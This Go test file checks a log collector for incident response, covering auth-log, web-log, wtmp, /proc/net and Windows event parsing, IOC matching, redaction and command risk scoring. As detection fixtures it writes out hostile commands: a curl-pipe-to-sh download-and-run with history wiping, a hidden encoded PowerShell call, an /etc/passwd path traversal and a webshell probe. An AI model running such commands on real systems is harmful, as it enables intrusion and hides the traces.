package collect

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

var testLoc = time.FixedZone("CST", 8*3600)

func TestParseAuthLineSSH(t *testing.T) {
	now := time.Date(2026, 12, 25, 10, 0, 0, 0, testLoc)
	cases := []struct {
		line string
		kind string
		ip   string
		user string
	}{
		{"Dec 24 03:10:05 web sshd[31337]: Accepted password for root from 45.153.240.10 port 55000 ssh2", "logon_ok", "45.153.240.10", "root"},
		{"Dec 24 03:10:00 web sshd[31336]: Failed password for admin from 45.153.240.10 port 54999 ssh2", "logon_fail", "45.153.240.10", "admin"},
		{"Dec 24 03:09:59 web sshd[31335]: Invalid user oracle from 185.220.101.5 port 42310", "logon_fail", "185.220.101.5", "oracle"},
		{"2026-12-24T03:11:00.123456+08:00 web sshd[31338]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=45.153.240.10 user=root", "logon_fail", "45.153.240.10", "root"},
		{"Dec 24 03:12:00 web sshd[31340]: Connection closed by authenticating user admin 45.153.240.10 port 55001 [preauth]", "ssh_preauth", "45.153.240.10", "admin"},
		{"Dec 24 03:13:00 web sshd[31341]: pam_unix(sshd:session): session opened for user root(uid=0) by root(uid=0)", "session_opened", "", "root"},
	}
	for _, c := range cases {
		e := ParseAuthLine(c.line, testLoc, now)
		if e == nil {
			t.Fatalf("nil event for %q", c.line)
		}
		if e.Kind != c.kind || e.IP != c.ip || e.User != c.user {
			t.Errorf("line %q: got kind=%s ip=%s user=%s, want %s/%s/%s", c.line, e.Kind, e.IP, e.User, c.kind, c.ip, c.user)
		}
		// syslog lines get the current year: Dec 24 with now=Dec 25 must be 2026.
		if e.T.Year() != 2026 {
			t.Errorf("line %q: year = %d, want 2026", c.line, e.T.Year())
		}
	}
}

func TestParseAuthLineSudoAccountsCron(t *testing.T) {
	now := time.Date(2026, 12, 25, 10, 0, 0, 0, testLoc)
	e := ParseAuthLine(`2026-12-24T09:00:00+08:00 web sudo: www-data : TTY=unknown ; PWD=/var/www ; USER=root ; COMMAND=/usr/bin/curl -fsSL http://1.2.3.4/x.sh | sh`, testLoc, now)
	if e == nil || e.Kind != "sudo_ok" || e.User != "www-data" {
		t.Fatalf("sudo ok parse: %+v", e)
	}
	if !HasAny(e.Msg, "curl") || e.Sev == SevInfo {
		t.Errorf("sudo risky command not flagged: sev=%s msg=%s", e.Sev, e.Msg)
	}
	e = ParseAuthLine(`Dec 24 09:01:00 web sudo: bob : user NOT in sudoers ; TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/su`, testLoc, now)
	if e == nil || e.Kind != "sudo_denied" || e.Sev != SevMedium {
		t.Fatalf("sudo denied parse: %+v", e)
	}
	e = ParseAuthLine(`Dec 24 09:02:00 web useradd[4242]: new user: name=backup, UID=1002, GID=1002, home=/home/backup, shell=/bin/bash`, testLoc, now)
	if e == nil || e.Kind != "account_change" || e.Sev != SevHigh || !HasAny(e.Msg, "backup") {
		t.Fatalf("useradd parse: %+v", e)
	}
	e = ParseAuthLine(`Dec 24 09:03:00 web CROND[500]: (root) CMD (/usr/local/bin/watchdog.sh >/dev/null 2>&1)`, testLoc, now)
	if e == nil || e.Kind != "cron_run" || e.User != "root" {
		t.Fatalf("cron parse: %+v", e)
	}
	if ParseAuthLine("NTP integrity check failed", testLoc, now) != nil {
		t.Error("garbage line should be skipped")
	}
}

func TestParseWebRequest(t *testing.T) {
	line := `45.153.240.10 - - [24/Dec/2026:03:10:05 +0800] "GET /index.php?c=whoami HTTP/1.1" 200 123 "-" "sqlmap/1.7"`
	r := ParseWebRequest(line, testLoc)
	if r == nil {
		t.Fatal("nil request")
	}
	if r.IP != "45.153.240.10" || r.Status != 200 || r.Method != "GET" {
		t.Errorf("bad fields: %+v", r)
	}
	if r.T.Month() != time.December || r.T.Year() != 2026 {
		t.Errorf("bad time: %v", r.T)
	}
	if r.Why == "" {
		t.Errorf("why = %q, want webshell_param/exploit_tool/cmd_exec", r.Why)
	}
	benign := ParseWebRequest(`192.168.1.5 - - [24/Dec/2026:03:10:06 +0800] "GET /static/app.css HTTP/1.1" 200 5123 "https://example.com/" "Mozilla/5.0"`, testLoc)
	if benign == nil || benign.Why != "" {
		t.Errorf("benign request flagged: %+v", benign)
	}
	exec := ParseWebRequest(`1.2.3.4 - - [24/Dec/2026:03:10:07 +0800] "POST /upload/x.php HTTP/1.1" 200 45 "-" "-"} `, testLoc)
	if exec != nil && exec.Why != "php_post" && exec.Why != "cmd_exec" {
		t.Errorf("post php why = %q", exec.Why)
	}
	lfi := ParseWebRequest(`1.2.3.4 - - [24/Dec/2026:03:10:08 +0800] "GET /download.php?f=../../../../etc/passwd HTTP/1.1" 200 999 "-" "curl/8.0"`, testLoc)
	if lfi == nil || lfi.Why != "cmd_exec" {
		t.Errorf("path traversal why = %q", lfi.Why)
	}
	if ParseWebRequest("<log entry garbage>", testLoc) != nil {
		t.Error("garbage line should be skipped")
	}
}

func TestParseWTMP(t *testing.T) {
	var buf bytes.Buffer
	writeRec := func(typ int16, user, line, host string, addr [16]byte, sec uint32) {
		rec := make([]byte, 384)
		binary.LittleEndian.PutUint16(rec[0:], uint16(typ))
		binary.LittleEndian.PutUint32(rec[4:], 4321)
		copy(rec[8:], line)
		copy(rec[44:], user)
		copy(rec[76:], host)
		binary.LittleEndian.PutUint32(rec[340:], sec)
		copy(rec[348:], addr[:])
		buf.Write(rec)
	}
	var a4 [16]byte
	a4[0], a4[1], a4[2], a4[3] = 45, 153, 240, 10 // v4-mapped style used by kernel
	writeRec(7, "root", "pts/0", "10.0.0.9", a4, 1766545800)
	var z [16]byte
	writeRec(2, "", "", "", z, 1766545000)      // BOOT_TIME; RUN_LVL (1) is not a login
	writeRec(8, "", "pts/0", "", z, 1766545900) // DEAD_PROCESS, skipped

	var got []WtmpEntry
	if err := ParseWTMP(bytes.NewReader(buf.Bytes()), func(e WtmpEntry) error {
		got = append(got, e)
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	if len(got) != 2 {
		t.Fatalf("got %d entries, want 2", len(got))
	}
	if got[0].User != "root" || got[0].Addr != "45.153.240.10" || got[0].Line != "pts/0" {
		t.Errorf("login entry: %+v", got[0])
	}
	if got[1].Type != utBootTime {
		t.Errorf("boot entry: %+v", got[1])
	}
}

func TestParseProcNetLine(t *testing.T) {
	local, remote, st, uid, inode, ok := ParseProcNetLine(
		"   0: 0100007F:001B 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 12345 1 ffff 100 0 0 10 0")
	if !ok || local != "127.0.0.1:27" || remote != "0.0.0.0:0" || st != 10 || uid != 1000 || inode != "12345" {
		t.Fatalf("tcp: local=%q remote=%q st=%d uid=%d inode=%q ok=%v", local, remote, st, uid, inode, ok)
	}
	local, remote, _, _, _, ok = ParseProcNetLine(
		"   1: 00000000000000000000000000000000:0016 00A0BC0D00000000FF00EEDDCCBBAA99:9C41 01 00000000:00000000 00:00000000 00000000     0        0 999 1")
	if !ok || local != "[::]:22" || remote != "[dbc:a000::ddee:ff:99aa:bbcc]:40001" {
		t.Fatalf("tcp6: local=%q remote=%q ok=%v", local, remote, ok)
	}
	if _, _, _, _, _, ok := ParseProcNetLine("  sl  local_address rem_address   st tx_queue"); ok {
		t.Error("header should fail")
	}
}

const fakeEvents = `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>
<System><Provider Name='Microsoft-Windows-Security-Auditing' Guid='{54849625-5478-4994-a5ba-3e3b0328c30d}'/><EventID>4624</EventID><Version>2</Version>
<Level>0</Level><Task>12544</Task><Opcode>0</Opcode><TimeCreated SystemTime='2026-12-24T02:00:00.123Z'/><EventRecordID>9991</EventRecordID>
<Execution ProcessID='1000' ThreadID='2000'/><Channel>Security</Channel><Computer>IR-PC</Computer><Security UserID='S-1-5-18'/></System>
<EventData><Data Name='SubjectUserSid'>S-1-0-0</Data><Data Name='TargetUserSid'>S-1-5-21-1001</Data>
<Data Name='TargetUserName'>admin</Data><Data Name='TargetDomainName'>IR-PC</Data><Data Name='LogonType'>10</Data>
<Data Name='IpAddress'>45.153.240.10</Data><Data Name='WorkstationName'>ATTACKBOX</Data>
<Data Name='AuthenticationPackageName'>Negotiate</Data></EventData></Event>
<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>
<System><Provider Name='Microsoft-Windows-Eventlog'/><EventID>1102</EventID><Version>0</Version>
<Level>4</Level><TimeCreated SystemTime='2026-12-24T08:00:00Z'/><EventRecordID>9992</EventRecordID>
<Channel>Security</Channel><Computer>IR-PC</Computer><Security UserID='S-1-5-18'/></System>
<EventData><Data></Data></EventData></Event>
`

func TestParseWinEventStream(t *testing.T) {
	var evs []*rawEvent
	if err := ParseWinEventStream(strings.NewReader(fakeEvents), func(r *rawEvent) error {
		evs = append(evs, r)
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	if len(evs) != 2 {
		t.Fatalf("got %d events, want 2", len(evs))
	}
	r := evs[0]
	if r.EventID != 4624 || r.Computer != "IR-PC" || r.RecordID != "9991" {
		t.Errorf("system fields: %+v", r)
	}
	if r.Time.Year() != 2026 || r.Time.Hour() != 2 {
		t.Errorf("time: %v", r.Time)
	}
	if v := r.val("TargetUserName"); v != "admin" {
		t.Errorf("val TargetUserName = %q", v)
	}
	if ip := r.ip(); ip != "45.153.240.10" {
		t.Errorf("ip = %q", ip)
	}
	e := NormalizeWinEvent(evs[0], nil)
	if e.Kind != "logon_ok" || e.IP != "45.153.240.10" || e.User != `IR-PC\admin` {
		t.Errorf("4624 normalize: kind=%s ip=%s user=%s", e.Kind, e.IP, e.User)
	}
	e = NormalizeWinEvent(evs[1], nil)
	if e.Kind != "log_cleared" || e.Sev != SevCritical {
		t.Errorf("1102 normalize: %+v", e)
	}
}

func TestXPathBuilding(t *testing.T) {
	spec := ChanSpec{Name: "Security", IDs: []int{4624, 4625}}
	x := spec.XPath(7 * 24 * 3600 * 1000)
	if !strings.Contains(x, "EventID=4624") || !strings.Contains(x, "timediff(@SystemTime) <= 604800000") {
		t.Errorf("xpath = %s", x)
	}
}

func TestForEachLineAndTailLines(t *testing.T) {
	dir := t.TempDir()
	plain := filepath.Join(dir, "app.log")
	content := "line1\nline2\r\nline3\nno-newline-tail"
	if err := os.WriteFile(plain, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	var lines []string
	_, tr, err := TailLines(context.Background(), plain, 1<<20, func(l []byte) error {
		lines = append(lines, string(l))
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if tr || strings.Join(lines, "|") != "line1|line2|line3|no-newline-tail" {
		t.Errorf("plain tail: %v tr=%v", lines, tr)
	}
	// Force the seeked-tail path: keep only the last 8 bytes.
	lines = nil
	_, tr, err = TailLines(context.Background(), plain, 8, func(l []byte) error {
		lines = append(lines, string(l))
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	// The remaining 8 bytes are the tail of a longer line with no newline,
	// so the partial fragment is dropped and nothing is emitted.
	if !tr || len(lines) != 0 {
		t.Errorf("seeked tail: %v tr=%v", lines, tr)
	}
	// gzip path
	gzPath := filepath.Join(dir, "rot.log.gz")
	f, _ := os.Create(gzPath)
	zw := gzip.NewWriter(f)
	zw.Write([]byte("a\nbb\nccc\n"))
	zw.Close()
	f.Close()
	lines = nil
	_, tr, err = TailLines(context.Background(), gzPath, 7, func(l []byte) error {
		lines = append(lines, string(l))
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if !tr || strings.Join(lines, "|") != "ccc" {
		t.Errorf("gz tail: %v tr=%v", lines, tr)
	}
}

func TestIPAggAndIOC(t *testing.T) {
	agg := NewIPAgg(2)
	agg.Add("1.2.3.4", "ssh_fail", time.Now(), "root", false)
	agg.Add("::ffff:1.2.3.4", "ssh_fail", time.Now(), "admin", false) // same IP, normalized
	agg.Add("1.2.3.4", "ssh_ok", time.Now(), "root", true)
	agg.Add("5.6.7.8", "ssh_fail", time.Now(), "", false)
	agg.Add("9.9.9.9", "ssh_fail", time.Now(), "", false) // overflow
	if agg.Len() != 2 || agg.Overflow != 1 {
		t.Fatalf("len=%d overflow=%d", agg.Len(), agg.Overflow)
	}
	s := agg.Get("1.2.3.4")
	if s.Fail != 2 || s.OK != 1 || len(s.Users) != 2 {
		t.Errorf("stats: %+v", s)
	}
	if list := agg.List(); len(list) == 0 || list[0].IP != "1.2.3.4" {
		t.Errorf("sort: %+v", list)
	}

	iocs, err := LoadIOCs("")
	_ = iocs
	if err == nil {
		t.Error("empty path should error")
	}
	path := filepath.Join(t.TempDir(), "ioc.txt")
	os.WriteFile(path, []byte("45.153.240.10\n1.2.3.4 # comment\nbad.host.example\n5fcdbb720a164b2ee20fe7417cda0fbeaa0f17d3a2dc9a4cfa7bdfceb7c85b93\n"), 0o644)
	iocs, err = LoadIOCs(path)
	if err != nil || iocs.Count != 4 {
		t.Fatalf("count=%d err=%v", iocs.Count, err)
	}
	if k, v := iocs.MatchText("login from 11.2.3.45 bad"); k != "" {
		t.Errorf("boundary match should not hit: %s %s", k, v)
	}
	if k, v := iocs.MatchText("login from 1.2.3.4 ok"); k != "ip" || v != "1.2.3.4" {
		t.Errorf("ip match: %s %s", k, v)
	}
	if k := iocs.MatchHash("5FCDBB720A164B2EE20FE7417CDA0FBEAA0F17D3A2DC9A4CFA7BDFCEB7C85B93"); !k {
		t.Error("hash match failed")
	}
}

func TestRedactAndClip(t *testing.T) {
	out := Redact("mysql -u root -pSup3rSecret db --host=x; password=TopSecret123; token: abcdefgh12345678")
	if HasAny(out, "Sup3rSecret", "TopSecret123", "abcdefgh12345678") {
		t.Errorf("leak: %s", out)
	}
	if Redact("safe command -v") != "safe command -v" {
		t.Error("redact changed safe text")
	}
	if got := Clip("abcdefg", 4); len(got) != 4+3 || !strings.HasSuffix(got, "…") {
		t.Errorf("clip: %q", got)
	}
	if got := Clip("中文测试内容", 6); len(got) > 9 {
		t.Errorf("clip rune boundary: %q", got)
	}
}

func TestNormalizeIPAndPrivate(t *testing.T) {
	if NormalizeIP("[::ffff:45.153.240.10]:80") != "45.153.240.10" {
		t.Errorf("v4-mapped: %s", NormalizeIP("[::ffff:45.153.240.10]:80"))
	}
	if !IsExternalIPStr("45.153.240.10") || IsExternalIPStr("10.0.0.5") || IsExternalIPStr("127.0.0.1") ||
		IsExternalIPStr("fe80::1") || IsExternalIPStr("not-an-ip") {
		t.Error("external/private classification wrong")
	}
}

func TestShellRiskScoring(t *testing.T) {
	hits, score := ShellRisk("curl http://1.2.3.4/x.sh | sh && history -c")
	if score < 40 || !HasAny(strings.Join(hits, ","), "download_exec", "anti_forensics") {
		t.Errorf("shell risk: %v %d", hits, score)
	}
	_, score = ShellRisk("tar czf /backup/home.tgz /home")
	if score != 0 {
		t.Errorf("benign scored %d", score)
	}
	hits, score = CmdRisk("powershell -enc AAAA -w hidden")
	if score < 50 || !HasAny(strings.Join(hits, ","), "encoded_command", "hidden_window") {
		t.Errorf("cmd risk: %v %d", hits, score)
	}
}
